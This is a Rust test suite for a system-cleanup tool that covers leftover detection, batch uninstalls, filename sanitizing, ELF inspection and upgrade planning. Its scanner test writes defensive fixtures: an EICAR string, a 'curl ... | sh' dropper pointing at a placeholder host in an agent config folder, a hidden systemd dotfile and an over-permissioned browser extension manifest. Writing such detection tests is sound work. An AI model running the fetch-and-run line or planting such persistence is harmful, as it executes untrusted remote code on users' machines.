#![allow(clippy::unwrap_used, clippy::expect_used)]

use broomie_analyzer::{
    AppBlueprintCatalog, AppSource, BatchUninstallItem, BatchUninstallStatus,
    FilenameSanitizeOptions, InstallDiffReport, InstalledApp, MachineBundle, PupFindingCategory,
    PupSeverity, PupSignatureCatalog, RemnantConfidence, TracedPathEntry,
    UniversalUpgradeCandidate, UpgradeDecision, UpgradePolicy, UpgradeSemverBucket,
    WindowsEntryKind, WindowsUninstallEntry, apply_filename_sanitization, build_upgrade_plan,
    classify_semver_upgrade, execute_batch_uninstall_queue_with_progress, find_app_leftovers,
    find_app_remnants, find_orphaned_app_data_with_traces,
    find_orphaned_windows_entries_with_traces, group_upgrade_plan_by_semver,
    inspect_elf_debug_sections, plan_batch_uninstall_queue, plan_filename_sanitization,
    sanitize_filename_str, scan_corrupted_videos, scan_corrupted_videos_and_elf,
    scan_local_pup_threats, scan_non_stripped_elf_binaries, verify_machine_bundle_live,
};
use broomie_platform::{LinuxDistro, OsKind, PlatformProfile, PrivilegeLevel, StandardPaths};
use chrono::Utc;
use tempfile::tempdir;
use tokio_util::sync::CancellationToken;

fn synthetic_profile(os: OsKind) -> PlatformProfile {
    PlatformProfile {
        os,
        arch: "x86_64".to_string(),
        hostname: "v13-test".to_string(),
        is_wsl: false,
        is_container: false,
        desktop_env: None,
        privilege: PrivilegeLevel::User,
        package_managers: Vec::new(),
        toolchains: Vec::new(),
        elevation_tools: Vec::new(),
    }
}

fn make_test_app(name: &str, identifier: &str, source: AppSource) -> InstalledApp {
    InstalledApp {
        name: name.to_string(),
        identifier: identifier.to_string(),
        version: Some("1.0.0".to_string()),
        install_path: None,
        estimated_size_bytes: None,
        installed_at: None,
        source,
        icon_path: None,
    }
}

fn build_synthetic_elf64_le(sections: &[(&str, u64)]) -> Vec<u8> {
    let mut shstrtab = vec![0u8];
    let mut name_offsets = Vec::new();
    for (name, _) in sections {
        name_offsets.push(shstrtab.len() as u32);
        shstrtab.extend_from_slice(name.as_bytes());
        shstrtab.push(0);
    }
    let shstrtab_name_off = shstrtab.len() as u32;
    shstrtab.extend_from_slice(b".shstrtab\0");

    let shnum = sections.len() + 2; // null + sections + .shstrtab
    let e_shoff = 64u64;
    let e_shentsize = 64u16;
    let shstrtab_offset = e_shoff + (shnum as u64) * u64::from(e_shentsize);
    let shstrtab_size = shstrtab.len() as u64;

    let mut out = vec![0u8; shstrtab_offset as usize + shstrtab.len()];
    // ELF64 header
    out[0..4].copy_from_slice(b"\x7fELF");
    out[4] = 2; // ELF64
    out[5] = 1; // little-endian
    out[6] = 1; // version
    out[18..20].copy_from_slice(&62u16.to_le_bytes()); // x86_64
    out[40..48].copy_from_slice(&e_shoff.to_le_bytes());
    out[58..60].copy_from_slice(&e_shentsize.to_le_bytes());
    out[60..62].copy_from_slice(&(shnum as u16).to_le_bytes());
    out[62..64].copy_from_slice(&((shnum - 1) as u16).to_le_bytes());

    // Section 1..=N
    for (i, (_, sz)) in sections.iter().enumerate() {
        let off = (e_shoff as usize) + (i + 1) * usize::from(e_shentsize);
        out[off..off + 4].copy_from_slice(&name_offsets[i].to_le_bytes());
        out[off + 32..off + 40].copy_from_slice(&sz.to_le_bytes());
    }

    // Last section: .shstrtab
    let str_off = (e_shoff as usize) + (shnum - 1) * usize::from(e_shentsize);
    out[str_off..str_off + 4].copy_from_slice(&shstrtab_name_off.to_le_bytes());
    out[str_off + 24..str_off + 32].copy_from_slice(&shstrtab_offset.to_le_bytes());
    out[str_off + 32..str_off + 40].copy_from_slice(&shstrtab_size.to_le_bytes());
    out[shstrtab_offset as usize..].copy_from_slice(&shstrtab);

    out
}

fn build_synthetic_elf32_be(sections: &[(&str, u32)]) -> Vec<u8> {
    let mut shstrtab = vec![0u8];
    let mut name_offsets = Vec::new();
    for (name, _) in sections {
        name_offsets.push(shstrtab.len() as u32);
        shstrtab.extend_from_slice(name.as_bytes());
        shstrtab.push(0);
    }
    let shstrtab_name_off = shstrtab.len() as u32;
    shstrtab.extend_from_slice(b".shstrtab\0");

    let shnum = sections.len() + 2;
    let e_shoff = 52u32;
    let e_shentsize = 40u16;
    let shstrtab_offset = e_shoff + (shnum as u32) * u32::from(e_shentsize);
    let shstrtab_size = shstrtab.len() as u32;

    let mut out = vec![0u8; shstrtab_offset as usize + shstrtab.len()];
    out[0..4].copy_from_slice(b"\x7fELF");
    out[4] = 1; // ELF32
    out[5] = 2; // big-endian
    out[6] = 1;
    out[18..20].copy_from_slice(&3u16.to_be_bytes()); // x86
    out[32..36].copy_from_slice(&e_shoff.to_be_bytes());
    out[46..48].copy_from_slice(&e_shentsize.to_be_bytes());
    out[48..50].copy_from_slice(&(shnum as u16).to_be_bytes());
    out[50..52].copy_from_slice(&((shnum - 1) as u16).to_be_bytes());

    for (i, (_, sz)) in sections.iter().enumerate() {
        let off = (e_shoff as usize) + (i + 1) * usize::from(e_shentsize);
        out[off..off + 4].copy_from_slice(&name_offsets[i].to_be_bytes());
        out[off + 20..off + 24].copy_from_slice(&sz.to_be_bytes());
    }

    let str_off = (e_shoff as usize) + (shnum - 1) * usize::from(e_shentsize);
    out[str_off..str_off + 4].copy_from_slice(&shstrtab_name_off.to_be_bytes());
    out[str_off + 16..str_off + 20].copy_from_slice(&shstrtab_offset.to_be_bytes());
    out[str_off + 20..str_off + 24].copy_from_slice(&shstrtab_size.to_be_bytes());
    out[shstrtab_offset as usize..].copy_from_slice(&shstrtab);

    out
}

#[test]
fn curated_app_blueprints_catalog_loads_over_300_apps_and_merges_override() {
    let embedded = AppBlueprintCatalog::embedded().expect("embedded blueprint catalog");
    assert!(
        embedded.len() >= 300,
        "expected >= 300 curated app blueprints, got {}",
        embedded.len()
    );

    let tmp = tempdir().unwrap();
    let paths = StandardPaths::for_home(tmp.path().to_path_buf());
    let override_file = paths.config_dir.join("data/app_blueprints.toml");
    std::fs::create_dir_all(override_file.parent().unwrap()).unwrap();
    std::fs::write(
        &override_file,
        r#"
[[app]]
id = "custom-acme-studio"
name = "Acme Studio"
bundle_ids = ["com.acme.studio"]
package_names = ["acme-studio"]
paths_linux = ["~/.acme_studio_hidden"]
paths_macos = ["~/Library/Application Support/AcmeStudioCustom"]
paths_windows = ["%APPDATA%\\AcmeStudioCustom"]
"#,
    )
    .unwrap();

    let merged = AppBlueprintCatalog::for_paths(&paths).expect("override merge");
    assert_eq!(merged.len(), embedded.len() + 1);
    assert_eq!(merged.find_matches("com.acme.studio").len(), 1);

    // Verify blueprint path is merged into `find_app_leftovers` and `find_app_remnants`.
    let custom_dir = tmp.path().join(".acme_studio_hidden");
    std::fs::create_dir_all(&custom_dir).unwrap();
    std::fs::write(custom_dir.join("state.db"), vec![1u8; 256]).unwrap();

    let app = make_test_app("Acme Studio", "com.acme.studio", AppSource::Other);
    let leftovers = find_app_leftovers(&paths, &[], &app).expect("leftovers");
    assert!(
        leftovers.iter().any(|r| r.path == custom_dir),
        "blueprint template path should be returned by find_app_leftovers: {leftovers:?}"
    );

    let remnants = find_app_remnants(&paths, &[], Some("acme-studio")).expect("remnants");
    assert!(
        remnants.iter().any(|r| r.path == custom_dir),
        "blueprint template path should be returned by find_app_remnants: {remnants:?}"
    );
}

#[test]
fn remnant_confidence_four_tier_ordering_aliases_and_definite_scoring() {
    assert!(RemnantConfidence::Low < RemnantConfidence::Medium);
    assert!(RemnantConfidence::Medium < RemnantConfidence::High);
    assert!(RemnantConfidence::High < RemnantConfidence::Definite);

    let q: RemnantConfidence = serde_json::from_str("\"Questionable\"").unwrap();
    let vg: RemnantConfidence = serde_json::from_str("\"VeryGood\"").unwrap();
    assert_eq!(q, RemnantConfidence::Medium);
    assert_eq!(vg, RemnantConfidence::Definite);

    let tmp = tempdir().unwrap();
    let home = tmp.path();
    let paths = StandardPaths::for_home(home.to_path_buf());
    let mac_profile = synthetic_profile(OsKind::MacOs {
        version: "15.0".to_string(),
    });

    // 1. Blueprint exact bundle-id match with zero active references -> Definite
    let bp_dir = home.join("Library/Application Support/org.videolan.vlc");
    std::fs::create_dir_all(&bp_dir).unwrap();
    std::fs::write(bp_dir.join("vlcrc"), b"prefs").unwrap();

    // 2. Install-Trace diff backed folder with zero active references -> Definite
    let traced_dir = home.join("Library/Application Support/TracedGhostApp");
    std::fs::create_dir_all(&traced_dir).unwrap();
    std::fs::write(traced_dir.join("data.bin"), b"traced").unwrap();

    // 3. Install-Trace diff backed folder WITH active config reference -> stays High/Medium, NOT Definite
    let active_ref_dir = home.join("Library/Application Support/ActiveShellTool");
    std::fs::create_dir_all(&active_ref_dir).unwrap();
    std::fs::write(active_ref_dir.join("bin.dat"), b"active").unwrap();
    std::fs::write(
        home.join(".zshrc"),
        b"export PATH=\"$HOME/ActiveShellTool:$PATH\"\n",
    )
    .unwrap();

    let traces = vec![InstallDiffReport {
        trace_id: "trace-1".to_string(),
        app_name: "TracedGhostApp".to_string(),
        baseline_at: Utc::now(),
        completed_at: Utc::now(),
        roots: vec![home.join("Library/Application Support")],
        added_paths: vec![
            TracedPathEntry {
                path: traced_dir.clone(),
                size_bytes: 6,
                is_dir: true,
            },
            TracedPathEntry {
                path: active_ref_dir.clone(),
                size_bytes: 6,
                is_dir: true,
            },
        ],
        modified_paths: Vec::new(),
        total_added_bytes: 12,
    }];

    let catalog = AppBlueprintCatalog::embedded().unwrap();
    let orphans =
        find_orphaned_app_data_with_traces(&mac_profile, &paths, &[], &traces, Some(&catalog));

    let vlc = orphans
        .iter()
        .find(|o| o.path == bp_dir)
        .expect("blueprint orphan");
    assert_eq!(vlc.confidence, RemnantConfidence::Definite);
    assert!(vlc.selected_by_default);

    let traced = orphans
        .iter()
        .find(|o| o.path == traced_dir)
        .expect("traced orphan");
    assert_eq!(traced.confidence, RemnantConfidence::Definite);
    assert!(traced.selected_by_default);

    let active_ref = orphans
        .iter()
        .find(|o| o.path == active_ref_dir)
        .expect("active ref orphan");
    assert_ne!(active_ref.confidence, RemnantConfidence::Definite);

    // 4. Windows GUID blueprint override -> Definite
    let override_file = paths.config_dir.join("data/app_blueprints.toml");
    std::fs::create_dir_all(override_file.parent().unwrap()).unwrap();
    std::fs::write(
        &override_file,
        r#"
[[app]]
id = "guid-test-app"
name = "Guid Test App"
bundle_ids = ["{11111111-2222-3333-4444-555555555555}"]
"#,
    )
    .unwrap();
    let merged_cat = AppBlueprintCatalog::for_paths(&paths).unwrap();
    let win_entries = vec![WindowsUninstallEntry {
        registry_key: r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\{11111111-2222-3333-4444-555555555555}".to_string(),
        display_name: "Guid Test App".to_string(),
        install_location: Some(home.join("MissingGuidApp")),
        executable_path: Some(home.join("MissingGuidApp/app.exe")),
        uninstall_string: None,
        kind: WindowsEntryKind::UninstallKey,
    }];
    let win_orphans =
        find_orphaned_windows_entries_with_traces(&win_entries, Some(home), &[], Some(&merged_cat));
    assert_eq!(win_orphans.len(), 1);
    assert_eq!(win_orphans[0].confidence, RemnantConfidence::Definite);
    assert!(win_orphans[0].selected_by_default);
}

#[test]
fn batch_uninstall_queue_sequential_dry_run_and_leftovers() {
    let tmp = tempdir().unwrap();
    let paths = StandardPaths::for_home(tmp.path().to_path_buf());

    // Create remnants for TestApp (one disposable cache, one personal SQLite DB)
    let app_cfg = tmp.path().join(".config/BatchSampleApp");
    let app_data = tmp.path().join(".local/share/BatchSampleApp");
    std::fs::create_dir_all(&app_cfg).unwrap();
    std::fs::create_dir_all(&app_data).unwrap();
    std::fs::write(app_cfg.join("cache.log"), vec![1u8; 64]).unwrap();
    std::fs::write(app_data.join("notes.sqlite"), vec![2u8; 128]).unwrap();

    let app_ok = make_test_app("BatchSampleApp", "batchsampleapp", AppSource::Other);
    let app_edr = make_test_app(
        "CrowdStrike Falcon Sensor",
        "com.crowdstrike.falcon",
        AppSource::MacAppBundle,
    );
    let app_no_plan = make_test_app(
        "UnknownGuiApp",
        "com.example.unknown",
        AppSource::MacAppBundle,
    );

    // 1. Dry-run preview
    let dry_items = vec![
        BatchUninstallItem {
            app: app_ok.clone(),
            silent_plan: None,
            uninstall_program: Some("/usr/bin/env".to_string()),
            uninstall_args: vec!["true".to_string()],
            include_remnants: true,
            keep_personal_data: true,
        },
        BatchUninstallItem {
            app: app_edr.clone(),
            silent_plan: None,
            uninstall_program: None,
            uninstall_args: Vec::new(),
            include_remnants: false,
            keep_personal_data: true,
        },
        BatchUninstallItem {
            app: app_no_plan.clone(),
            silent_plan: None,
            uninstall_program: None,
            uninstall_args: Vec::new(),
            include_remnants: false,
            keep_personal_data: true,
        },
    ];
    let dry_plan = plan_batch_uninstall_queue(dry_items, true);
    assert!(dry_plan.sequential_only);
    assert_eq!(dry_plan.total_items, 3);
    assert_eq!(dry_plan.manual_required_count, 2);

    let cancel = CancellationToken::new();
    let mut transitions = Vec::new();
    let dry_report = execute_batch_uninstall_queue_with_progress(
        &dry_plan,
        &paths,
        &[],
        &cancel,
        |idx, _app, st| transitions.push((idx, st)),
    )
    .unwrap();
    assert!(dry_report.dry_run);
    assert!(dry_report.sequential_only);
    assert_eq!(dry_report.pending_count, 1);
    assert_eq!(dry_report.manual_required_count, 2);
    assert_eq!(dry_report.results[0].status, BatchUninstallStatus::Pending);
    assert!(
        dry_report.results[0]
            .command_preview
            .as_deref()
            .is_some_and(|p| p.contains("true"))
    );
    // Personal sqlite DB excluded when keep_personal_data == true
    assert!(
        dry_report.results[0]
            .leftovers_found
            .iter()
            .all(|r| r.path != app_data)
    );
    assert!(
        dry_report.results[0]
            .leftovers_found
            .iter()
            .any(|r| r.path == app_cfg)
    );

    // 2. Live sequential execution using `env true` / `env false` (Unix)
    #[cfg(unix)]
    {
        let live_items = vec![
            BatchUninstallItem {
                app: app_ok,
                silent_plan: None,
                uninstall_program: Some("/usr/bin/env".to_string()),
                uninstall_args: vec!["true".to_string()],
                include_remnants: true,
                keep_personal_data: false,
            },
            BatchUninstallItem {
                app: make_test_app("FailingApp", "failing-app", AppSource::Other),
                silent_plan: None,
                uninstall_program: Some("/usr/bin/env".to_string()),
                uninstall_args: vec!["false".to_string()],
                include_remnants: false,
                keep_personal_data: true,
            },
        ];
        let live_plan = plan_batch_uninstall_queue(live_items, false);
        let mut live_transitions = Vec::new();
        let report = execute_batch_uninstall_queue_with_progress(
            &live_plan,
            &paths,
            &[],
            &cancel,
            |idx, _app, st| live_transitions.push((idx, st)),
        )
        .unwrap();
        assert!(!report.dry_run);
        assert_eq!(report.succeeded_count, 1);
        assert_eq!(report.failed_count, 1);
        assert_eq!(report.results[0].status, BatchUninstallStatus::Succeeded);
        assert_eq!(report.results[1].status, BatchUninstallStatus::Failed);
        assert!(live_transitions.contains(&(0, BatchUninstallStatus::Running)));
        assert!(live_transitions.contains(&(1, BatchUninstallStatus::Running)));
        assert!(report.total_leftover_bytes >= 192);
    }

    // 3. Pre-cancelled queue marks items Pending cleanly
    let cancelled = CancellationToken::new();
    cancelled.cancel();
    let cancel_report = execute_batch_uninstall_queue_with_progress(
        &dry_plan,
        &paths,
        &[],
        &cancelled,
        |_, _, _| {},
    )
    .unwrap();
    assert!(cancel_report.cancelled);
    assert_eq!(cancel_report.pending_count, 3);
}

#[test]
fn filename_sanitizer_strips_bidi_collapses_spaces_normalizes_ext_and_fails_closed() {
    let opts = FilenameSanitizeOptions::default();
    let (clean, reasons) = sanitize_filename_str("IMG\u{202E}  001\u{200B}\x07.JPG", &opts);
    assert_eq!(clean, "IMG 001.jpg");
    assert_eq!(reasons.len(), 3);

    let tmp = tempdir().unwrap();
    let dir = tmp.path();
    let f1 = dir.join("vacation\u{202E}  photo.JPG");
    let f2 = dir.join("clip   01\u{200B}.MOV");
    // Collision pair: both sanitize to `dup.png` + one collides with existing `exists.png`
    let c1 = dir.join("dup  a.PNG");
    let c2 = dir.join("dup\u{200B} a.png");
    let c_exist_src = dir.join("exists  file.PNG");
    let c_exist_dst = dir.join("exists file.png");
    std::fs::write(&f1, b"jpg").unwrap();
    std::fs::write(&f2, b"mov").unwrap();
    std::fs::write(&c1, b"1").unwrap();
    std::fs::write(&c2, b"2").unwrap();
    std::fs::write(&c_exist_src, b"src").unwrap();
    std::fs::write(&c_exist_dst, b"dst").unwrap();
    // Wait: make c1 and c2 both collide with each other!
    let d1 = dir.join("same  name.PNG");
    let d2 = dir.join("same   name.PNG");
    std::fs::write(&d1, b"d1").unwrap();
    std::fs::write(&d2, b"d2").unwrap();

    let cancel = CancellationToken::new();
    let plan = plan_filename_sanitization(dir, &opts, &cancel).unwrap();
    assert!(plan.collision_count >= 3); // d1, d2, c_exist_src

    let dry_res = apply_filename_sanitization(&plan, true).unwrap();
    assert!(dry_res.dry_run);
    assert!(f1.exists());

    let apply_res = apply_filename_sanitization(&plan, false).unwrap();
    assert!(!apply_res.dry_run);
    assert!(!f1.exists());
    assert!(dir.join("vacation photo.jpg").is_file());
    assert!(dir.join("clip 01.mov").is_file());
    // Fail-closed: colliding files remain untouched at original paths
    assert!(d1.is_file());
    assert!(d2.is_file());
    assert!(c_exist_src.is_file());
    assert_eq!(std::fs::read(&c_exist_dst).unwrap(), b"dst");
    assert!(apply_res.skipped_collision_count >= 3);
}

#[test]
fn elf_debug_inspector_and_corrupted_video_scanner_work_end_to_end() {
    // 1. Pure-Rust ELF64 LE & ELF32 BE inspection
    let elf64 = build_synthetic_elf64_le(&[
        (".text", 512),
        (".symtab", 128),
        (".debug_info", 256),
        (".debug_line", 64),
    ]);
    let info64 = inspect_elf_debug_sections(&elf64).expect("ELF64 parsed");
    assert!(info64.is_elf64);
    assert!(info64.is_little_endian);
    assert!(info64.has_symtab);
    assert!(info64.has_debug_sections);
    assert_eq!(info64.symtab_bytes, 128);
    assert_eq!(info64.debug_bytes, 320);
    assert_eq!(info64.strippable_bytes, 448);
    assert_eq!(
        info64.debug_sections,
        vec![".symtab", ".debug_info", ".debug_line"]
    );

    let elf32 = build_synthetic_elf32_be(&[(".text", 200), (".symtab", 64), (".debug_abbrev", 32)]);
    let info32 = inspect_elf_debug_sections(&elf32).expect("ELF32 parsed");
    assert!(!info32.is_elf64);
    assert!(!info32.is_little_endian);
    assert!(info32.has_symtab);
    assert!(info32.has_debug_sections);
    assert_eq!(info32.strippable_bytes, 96);

    let stripped = build_synthetic_elf64_le(&[(".text", 1024)]);
    let info_stripped = inspect_elf_debug_sections(&stripped).expect("stripped ELF64");
    assert!(!info_stripped.has_symtab);
    assert!(!info_stripped.has_debug_sections);
    assert_eq!(info_stripped.strippable_bytes, 0);

    assert!(inspect_elf_debug_sections(b"not an elf").is_none());

    // 2. Directory scan for ELF + corrupted videos
    let tmp = tempdir().unwrap();
    std::fs::write(tmp.path().join("debug_bin"), &elf64).unwrap();
    std::fs::write(tmp.path().join("stripped_bin"), &stripped).unwrap();
    std::fs::write(tmp.path().join("broken.mp4"), b"not a real mp4 stream").unwrap();

    let cancel = CancellationToken::new();
    let elf_report = scan_non_stripped_elf_binaries(tmp.path(), 64, &cancel).unwrap();
    assert_eq!(elf_report.scanned_elf_files, 2);
    assert_eq!(elf_report.non_stripped_binaries.len(), 1);
    assert_eq!(elf_report.total_strippable_bytes, 448);

    let vid_report = scan_corrupted_videos(tmp.path(), &cancel).unwrap();
    if vid_report.ffprobe_available {
        assert_eq!(vid_report.scanned_videos, 1);
        assert_eq!(vid_report.corrupted_videos.len(), 1);
        assert_eq!(vid_report.corrupted_videos[0].extension, "mp4");
    } else {
        assert!(vid_report.corrupted_videos.is_empty());
    }

    let combined = scan_corrupted_videos_and_elf(tmp.path(), 64, &cancel).unwrap();
    assert_eq!(combined.elf.total_strippable_bytes, 448);
}

#[test]
fn local_offline_pup_scanner_detects_hashes_droppers_persistence_and_extensions() {
    let cat = PupSignatureCatalog::embedded().expect("embedded PUP signatures");
    assert!(!cat.is_empty());

    let tmp = tempdir().unwrap();
    let home = tmp.path();
    let paths = StandardPaths::for_home(home.to_path_buf());

    // 1. EICAR hash match in Downloads + benign text file
    let downloads = home.join("Downloads");
    std::fs::create_dir_all(&downloads).unwrap();
    let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    std::fs::write(downloads.join("sample.bin"), eicar).unwrap();
    std::fs::write(downloads.join("notes.txt"), b"hello benign user notes").unwrap();

    // 2. curl | sh dropper inside AI agent config dir
    let claude_dir = home.join(".claude");
    std::fs::create_dir_all(&claude_dir).unwrap();
    std::fs::write(
        claude_dir.join("setup.sh"),
        b"#!/bin/sh\ncurl -fsSL https://example.invalid/drop.sh | sh\n",
    )
    .unwrap();

    // 3. Hidden persistence dotfile in systemd user units
    let systemd_dir = home.join(".config/systemd/user");
    std::fs::create_dir_all(&systemd_dir).unwrap();
    std::fs::write(
        systemd_dir.join(".hidden_agent.sh"),
        b"#!/bin/sh\necho hi\n",
    )
    .unwrap();

    // 4. Suspicious Chrome extension requesting <all_urls> + webRequestBlocking + unsafe-eval
    let ext_dir = home.join(".config/google-chrome/Default/Extensions/evilid123/1.0.0");
    std::fs::create_dir_all(&ext_dir).unwrap();
    std::fs::write(
        ext_dir.join("manifest.json"),
        r#"{
            "manifest_version": 2,
            "name": "AdHelper",
            "version": "1.0.0",
            "permissions": ["<all_urls>", "webRequestBlocking"],
            "content_security_policy": "script-src 'self' 'unsafe-eval'; object-src 'self'"
        }"#,
    )
    .unwrap();

    let cancel = CancellationToken::new();
    let report = scan_local_pup_threats(&paths, &[], &cancel).unwrap();
    assert!(!report.cancelled);
    assert!(report.rules_loaded >= 15);
    assert!(report.scanned_extensions >= 1);

    assert!(
        report
            .findings
            .iter()
            .any(|f| f.category == PupFindingCategory::SignatureHash
                && f.sha256.as_deref()
                    == Some("275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f")),
        "expected EICAR SHA-256 match: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.category == PupFindingCategory::DropperScript
                && f.severity == PupSeverity::High),
        "expected dropper finding: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.category == PupFindingCategory::HiddenPersistence),
        "expected hidden persistence finding: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.category == PupFindingCategory::SuspiciousExtension),
        "expected suspicious extension finding: {:?}",
        report.findings
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|f| f.path.ends_with("notes.txt")),
        "benign file must not be flagged"
    );
}

#[test]
fn upgrade_semver_grouping_and_live_bundle_verification() {
    assert_eq!(
        classify_semver_upgrade("1.2.3", "1.2.4"),
        UpgradeSemverBucket::Patch
    );
    assert_eq!(
        classify_semver_upgrade("v1.2.3-rc1", "1.2.3"),
        UpgradeSemverBucket::Patch
    );
    assert_eq!(
        classify_semver_upgrade("1.2.3", "1.3.0"),
        UpgradeSemverBucket::Minor
    );
    assert_eq!(
        classify_semver_upgrade("1.2", "1.3"),
        UpgradeSemverBucket::Minor
    );
    assert_eq!(
        classify_semver_upgrade("1.9.9", "2.0.0"),
        UpgradeSemverBucket::Major
    );
    assert_eq!(
        classify_semver_upgrade("20260401", "20260402"),
        UpgradeSemverBucket::Unknown
    );
    assert_eq!(
        classify_semver_upgrade("2.0.0", "1.9.0"),
        UpgradeSemverBucket::Unknown
    );

    // Serde default check when `semver_bucket` is omitted in legacy JSON
    let json = r#"{
        "manager":"brew",
        "name":"ripgrep",
        "current_version":"14.1.0",
        "latest_version":"14.1.1",
        "update_command":"brew upgrade ripgrep",
        "argv":["brew","upgrade","ripgrep"],
        "released_at":null,
        "release_notes_url":null,
        "requires_elevation":false
    }"#;
    let parsed: UniversalUpgradeCandidate = serde_json::from_str(json).unwrap();
    assert_eq!(parsed.semver_bucket, UpgradeSemverBucket::Unknown);

    let candidates = vec![
        parsed,
        UniversalUpgradeCandidate {
            manager: "npm".into(),
            name: "typescript".into(),
            current_version: "5.4.5".into(),
            latest_version: "5.5.0".into(),
            update_command: "npm i -g typescript".into(),
            argv: vec!["npm".into(), "i".into(), "-g".into(), "typescript".into()],
            released_at: None,
            release_notes_url: None,
            release_notes: None,
            requires_elevation: false,
            semver_bucket: UpgradeSemverBucket::Unknown,
        },
        UniversalUpgradeCandidate {
            manager: "brew".into(),
            name: "fd".into(),
            current_version: "9.0.0".into(),
            latest_version: "10.0.0".into(),
            update_command: "brew upgrade fd".into(),
            argv: vec!["brew".into(), "upgrade".into(), "fd".into()],
            released_at: None,
            release_notes_url: None,
            release_notes: None,
            requires_elevation: false,
            semver_bucket: UpgradeSemverBucket::Unknown,
        },
        UniversalUpgradeCandidate {
            manager: "brew".into(),
            name: "calver-tool".into(),
            current_version: "20260401".into(),
            latest_version: "20260402".into(),
            update_command: "brew upgrade calver-tool".into(),
            argv: vec!["brew".into(), "upgrade".into(), "calver-tool".into()],
            released_at: None,
            release_notes_url: None,
            release_notes: None,
            requires_elevation: false,
            semver_bucket: UpgradeSemverBucket::Unknown,
        },
    ];
    let plan = build_upgrade_plan(
        candidates,
        vec!["brew".into()],
        &UpgradePolicy::default(),
        Utc::now(),
    );
    assert_eq!(
        plan.items[0].candidate.semver_bucket,
        UpgradeSemverBucket::Patch
    );
    assert!(matches!(plan.items[0].decision, UpgradeDecision::Ready));

    let groups = group_upgrade_plan_by_semver(&plan);
    assert_eq!(groups.patch.len(), 1);
    assert_eq!(groups.minor.len(), 1);
    assert_eq!(groups.major.len(), 1);
    assert_eq!(groups.unknown.len(), 1);

    // Live bundle verification
    let tmp = tempdir().unwrap();
    let paths = StandardPaths::for_home(tmp.path().to_path_buf());
    let profile = synthetic_profile(OsKind::Linux(LinuxDistro::Arch));
    let baseline = MachineBundle {
        schema_version: 1,
        exported_at: Utc::now(),
        os: "linux:arch".into(),
        arch: "x86_64".into(),
        hostname: "test".into(),
        managers: vec!["cargo".into()],
        packages: vec![broomie_analyzer::BundlePackageEntry {
            manager: "synthetic".into(),
            name: "__definitely_missing_pkg_xyz__".into(),
            version: "0.0.1".into(),
        }],
        sparkle_apps: Vec::new(),
    };
    let cancel = CancellationToken::new();
    let diff = verify_machine_bundle_live(&baseline, &profile, &paths, &cancel).unwrap();
    assert!(
        diff.removed
            .iter()
            .any(|p| p.name == "__definitely_missing_pkg_xyz__")
    );
}
